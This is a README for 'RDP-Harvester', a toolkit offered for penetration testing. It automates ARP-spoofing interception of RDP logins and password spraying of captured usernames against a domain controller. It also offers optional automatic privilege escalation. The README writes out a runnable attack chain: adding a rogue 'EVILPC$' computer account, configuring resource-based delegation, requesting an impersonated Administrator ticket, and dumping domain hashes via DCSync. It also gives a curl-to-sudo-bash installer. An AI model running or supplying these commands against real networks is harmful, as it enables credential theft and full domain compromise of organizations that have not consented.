# RDP-Harvester

<p align="center">
  <img src="https://img.shields.io/badge/Version-2.0-blue.svg" />
  <img src="https://img.shields.io/badge/Platform-Linux-green.svg" />
  <img src="https://img.shields.io/badge/License-MIT-yellow.svg" />
  <img src="https://img.shields.io/badge/Python-3.8+-blue.svg" />
</p>

<p align="center">
  <strong>Multi-subnet RDP credential harvesting toolkit with automated MITM, credential extraction, and optional privilege escalation.</strong>
</p>

---

## 🎯 Features

- **Multi-Subnet MITM**: ARP spoofing across multiple networks simultaneously
- **Automated Credential Extraction**: Extract usernames/domains from RDP authentication  
- **Smart Credential Testing**: Test captured credentials with common password patterns
- **Optional Auto-Exploitation**: Automatic RBCD → DCSync privilege escalation
- **Storage-Optimized**: Captures authentication only, not full RDP sessions (~50-100 MB/day)
- **Real-Time Dashboard**: Live monitoring of captured credentials and system status
- **Modular Design**: Easy to extend and customize
- **Target Management**: Import from files, CSV, or auto-discover via network scans

---

## ⚠️ Legal Disclaimer

**FOR AUTHORIZED PENETRATION TESTING ONLY**

This tool is designed for authorized security assessments and penetration testing engagements. Unauthorized access to computer systems is illegal. Users are responsible for complying with all applicable laws and regulations. The authors assume no liability for misuse of this software.

**Before using:**
- ✅ Obtain written authorization
- ✅ Define scope of engagement  
- ✅ Understand client notification requirements
- ✅ Document all activities

---

## 🚀 Quick Start

### One-Line Installation

```bash
curl -sSL https://raw.githubusercontent.com/javalogicuser/rdp-harvester/main/install.sh | sudo bash
```

### Manual Installation

```bash
git clone https://github.com/javalogicuser/rdp-harvester.git
cd rdp-harvester
sudo chmod +x install.sh
sudo ./install.sh
```

### Configuration

```bash
# 1. Configure targets
nano /opt/rdp-harvest/config/targets.txt

# Add your target networks:
192.168.2.0/24
192.168.3.0/24
10.10.10.0/24

# 2. Configure settings
nano /opt/rdp-harvest/config/harvest.conf

# Update these values:
INTERFACE="eth0"                # Your network interface
DC_IP="192.168.2.135"          # Domain Controller IP
DOMAIN="example.local"          # Target domain
AUTO_EXPLOIT=false              # Manual exploitation (recommended)
```

### Usage

```bash
# Start harvesting
sudo rdp-harvest

# Monitor in real-time (open new terminal)
rdp-dashboard

# View captured credentials
cat /opt/rdp-harvest/credentials/CRITICAL_FINDINGS.txt

# Stop harvesting
Ctrl+C  # or: sudo pkill -f rdp-harvest
```

---

## 📚 How It Works

### Architecture

```
┌─────────────────────────────────────────────────────────┐
│                  RDP-Harvester Workflow                 │
└─────────────────────────────────────────────────────────┘
                           │
                           ▼
        ┌──────────────────────────────────────┐
        │  Bettercap MITM (ARP Spoofing)       │
        │  - Intercept RDP traffic             │
        │  - Capture authentication packets    │
        └──────────────────────────────────────┘
                           │
                           ▼
        ┌──────────────────────────────────────┐
        │  PCAP Analysis (tshark)              │
        │  - Extract usernames/domains         │
        │  - Parse RDP clientInfo              │
        └──────────────────────────────────────┘
                           │
                           ▼
        ┌──────────────────────────────────────┐
        │  Credential Testing (netexec)        │
        │  - Test with seasonal passwords      │
        │  - Validate against DC               │
        └──────────────────────────────────────┘
                           │
                           ▼
        ┌──────────────────────────────────────┐
        │  Optional Auto-Exploitation          │
        │  - RBCD delegation                   │
        │  - Service ticket request            │
        │  - DCSync attack                     │
        └──────────────────────────────────────┘
```

### Attack Flow

1. **MITM Setup**: Bettercap performs ARP spoofing on target subnets
2. **Traffic Capture**: Intercepts RDP authentication packets (not full sessions)
3. **Credential Extraction**: Uses tshark to parse usernames and domains from RDP traffic
4. **Credential Testing**: Tests captured usernames with common seasonal passwords
5. **Exploitation** (optional): Automatically performs RBCD → DCSync if enabled

---

## 🛠️ Tools & Commands

### Installed Commands

| Command | Description |
|---------|-------------|
| `rdp-harvest` | Start the main harvesting process |
| `rdp-targets` | Generate/import target lists |
| `rdp-dashboard` | Real-time monitoring dashboard |
| `rdp-cleanup` | Clean up old PCAPs and logs |

### File Locations

| Path | Contents |
|------|----------|
| `/opt/rdp-harvest/config/` | Configuration files |
| `/opt/rdp-harvest/pcaps/` | Captured traffic (auto-rotated) |
| `/opt/rdp-harvest/credentials/` | Extracted and valid credentials |
| `/opt/rdp-harvest/logs/` | Log files |
| `/opt/rdp-harvest/bin/` | Executable scripts |

---

## 📖 Documentation

- [Installation Guide](docs/INSTALLATION.md)
- [Usage Guide](docs/USAGE.md)
- [Configuration Reference](docs/CONFIGURATION.md)
- [Manual Exploitation](docs/EXPLOITATION.md)
- [Troubleshooting](docs/TROUBLESHOOTING.md)
- [Examples](examples/)

---

## 🎯 Target Management

### Method 1: Manual Configuration

```bash
nano /opt/rdp-harvest/config/targets.txt

# Add IPs or subnets:
192.168.2.135
192.168.3.0/24
10.10.10.0/24
```

### Method 2: Auto-Discovery

```bash
# Scan network for RDP servers
rdp-targets scan

# Import from CSV (hostname,ip,description)
rdp-targets csv hosts.csv

# Use NetExec
rdp-targets netexec
```

### Method 3: Import Existing File

```bash
# Copy your existing host list
cat my-rdp-hosts.txt > /opt/rdp-harvest/config/targets.txt
```

---

## ⚙️ Configuration Options

| Option | Description | Default | Recommended |
|--------|-------------|---------|-------------|
| `INTERFACE` | Network interface for MITM | `eth0` | Your primary interface |
| `DC_IP` | Domain Controller IP | `192.168.2.135` | Your DC |
| `DOMAIN` | Target domain | `example.local` | Your domain |
| `AUTO_EXPLOIT` | Automatic privilege escalation | `false` | `false` for testing |
| `MAX_PCAP_SIZE_MB` | Max PCAP size before rotation | `50` | `50` |
| `COMPRESS_PCAPS` | Auto-compress old PCAPs | `true` | `true` |
| `PCAP_RETENTION_DAYS` | Days to keep PCAPs | `7` | `3-7` |

---

## 🔓 Manual Exploitation Workflow

When `AUTO_EXPLOIT=false`, use this workflow after capturing valid credentials:

```bash
# Step 1: Verify credentials
netexec smb DC_IP -u username -p password -d domain

# Step 2: Add computer account
addcomputer.py -computer-name 'EVILPC$' -computer-pass 'ComplexPass123!' \
    -dc-ip DC_IP domain/username:password

# Step 3: Configure RBCD
rbcd.py -delegate-from 'EVILPC$' -delegate-to 'DC02$' \
    -action write -dc-ip DC_IP domain/username:password

# Step 4: Request Administrator ticket
getST.py -spn cifs/DC02.domain -impersonate Administrator \
    -dc-ip DC_IP domain/EVILPC$:ComplexPass123!

# Step 5: DCSync
export KRB5CCNAME=Administrator.ccache
secretsdump.py -k -no-pass domain/Administrator@DC02.domain \
    -outputfile dcsync_hashes
```

Full exploitation guide: [docs/EXPLOITATION.md](docs/EXPLOITATION.md)

---

## 📊 Storage Estimates

| Scenario | Daily Storage | Weekly Storage | Monthly Storage |
|----------|---------------|----------------|-----------------|
| 10 RDP users, auth only | 5-10 MB | 25-50 MB | 100-200 MB |
| 50 RDP users, auth only | 25-50 MB | 125-250 MB | 500 MB - 1 GB |
| 100 RDP users, auth only | 50-100 MB | 250-500 MB | 1-2 GB |

**With compression enabled:** Divide by ~10

---

## 🔒 Operational Security

### Recommended Settings for High-Security Environments

```bash
AUTO_EXPLOIT=false              # Manual exploitation only
COMPRESS_PCAPS=true             # Reduce storage footprint
PCAP_RETENTION_DAYS=3           # Short retention period
MAX_PCAP_SIZE_MB=10             # Frequent rotation
```

### Client Notification Triggers

Notify client when:
- ✅ Valid credentials captured
- ✅ Privilege escalation attempted  
- ✅ Domain Admin access achieved
- ✅ Sensitive data accessed

### Detection Considerations

- ⚠️ ARP spoofing can be detected by IDS/IPS systems
- ⚠️ Unusual network patterns may trigger alerts
- ⚠️ Computer account creation logged in Event ID 4741
- ⚠️ DCSync triggers Event ID 4662

---

## 🧪 Testing

### Pre-Deployment Testing

```bash
# 1. Test passive capture
sudo tcpdump -i eth0 -w test.pcap 'tcp port 3389'
# Let run 5-10 minutes, then Ctrl+C

# 2. Test credential extraction
tshark -r test.pcap -Y "rdp" -T fields -e rdp.clientInfo.userName

# 3. Test with known credentials (if available)
netexec smb DC_IP -u testuser -p testpass

# 4. Run harvester in safe mode
nano /opt/rdp-harvest/config/harvest.conf
# Set: AUTO_EXPLOIT=false
sudo rdp-harvest
# Monitor for 1 hour, then review results
```

### Troubleshooting

See detailed troubleshooting guide: [docs/TROUBLESHOOTING.md](docs/TROUBLESHOOTING.md)

**Common Issues:**

```bash
# Bettercap won't start
sudo bettercap -iface eth0  # Test manually
cat /opt/rdp-harvest/logs/bettercap.log  # Check logs

# No credentials captured
sudo tcpdump -i eth0 -c 10 'tcp port 3389'  # Verify RDP traffic exists

# Storage filling up
rdp-cleanup  # Run cleanup utility
```

---

## 🤝 Contributing

Contributions are welcome! Please see [CONTRIBUTING.md](CONTRIBUTING.md) for guidelines.

### Development Setup

```bash
git clone https://github.com/yourusername/rdp-harvester.git
cd rdp-harvester
sudo ./install.sh
# Make your changes
# Test thoroughly
# Submit PR
```

---

## 📝 Changelog

### Version 2.0 (2025-02-12)
- ✨ Multi-subnet support with comma-separated targets
- ✨ Auto-discovery tools (scan, CSV import, NetExec)
- ✨ Real-time dashboard with live statistics
- ✨ Optional automatic exploitation framework (RBCD → DCSync)
- ✨ Storage optimization (auth-only capture, auto-compression)
- ✨ Improved credential testing with seasonal passwords
- 🐛 Fixed credential extraction edge cases
- 📚 Complete documentation overhaul

### Version 1.0 (2025-01-15)
- Initial release
- Basic MITM functionality
- Manual exploitation only
- Single subnet support

---

## 📖 Related Projects

- [Bettercap](https://www.bettercap.org/) - Network MITM framework
- [Impacket](https://github.com/SecureAuthCorp/impacket) - Python network protocols
- [NetExec](https://github.com/Pennyw0rth/NetExec) - Network service exploitation
- [BloodHound](https://github.com/BloodHoundAD/BloodHound) - AD relationship mapping

---

## 🙏 Credits

**Core Technologies:**
- **Bettercap** - ARP spoofing and MITM capabilities
- **Impacket** - Windows protocol implementations (RBCD, DCSync)
- **NetExec** - Credential testing and SMB enumeration
- **Wireshark/tshark** - Packet analysis and credential extraction

**Developed for penetration testers and red teams**

---

## 📄 License

MIT License - see [LICENSE](LICENSE) file for details

Copyright (c) 2025 RDP-Harvester Contributors

---

## 📧 Support

- **Issues**: [GitHub Issues](https://github.com/javalogicuser/rdp-harvester/issues)
- **Discussions**: [GitHub Discussions](https://github.com/javalogicuser/rdp-harvester/discussions)
- **Security**: Report vulnerabilities via [GitHub Security Advisories](https://github.com/javalogicuser/rdp-harvester/security/advisories)

---

## ⚡ Quick Reference Card

```bash
# INSTALL
curl -sSL https://raw.githubusercontent.com/javalogicuser/rdp-harvester/main/install.sh | sudo bash

# CONFIGURE
nano /opt/rdp-harvest/config/targets.txt      # Add targets
nano /opt/rdp-harvest/config/harvest.conf     # Configure settings

# RUN
sudo rdp-harvest                               # Start harvesting
rdp-dashboard                                  # Monitor (new terminal)

# RESULTS
cat /opt/rdp-harvest/credentials/CRITICAL_FINDINGS.txt

# STOP
Ctrl+C                                         # Or: sudo pkill -f rdp-harvest

# CLEANUP
rdp-cleanup                                    # Clean old files

# TARGET MANAGEMENT
rdp-targets scan                               # Auto-discover
rdp-targets csv hosts.csv                      # Import CSV

# LOGS
tail -f /opt/rdp-harvest/logs/harvest_$(date +%Y%m%d).log
```

---

<p align="center">
  <strong>Made with ❤️ for penetration testers and red teamers</strong>
</p>

<p align="center">
  ⭐ Star this repo if you find it useful!
</p>
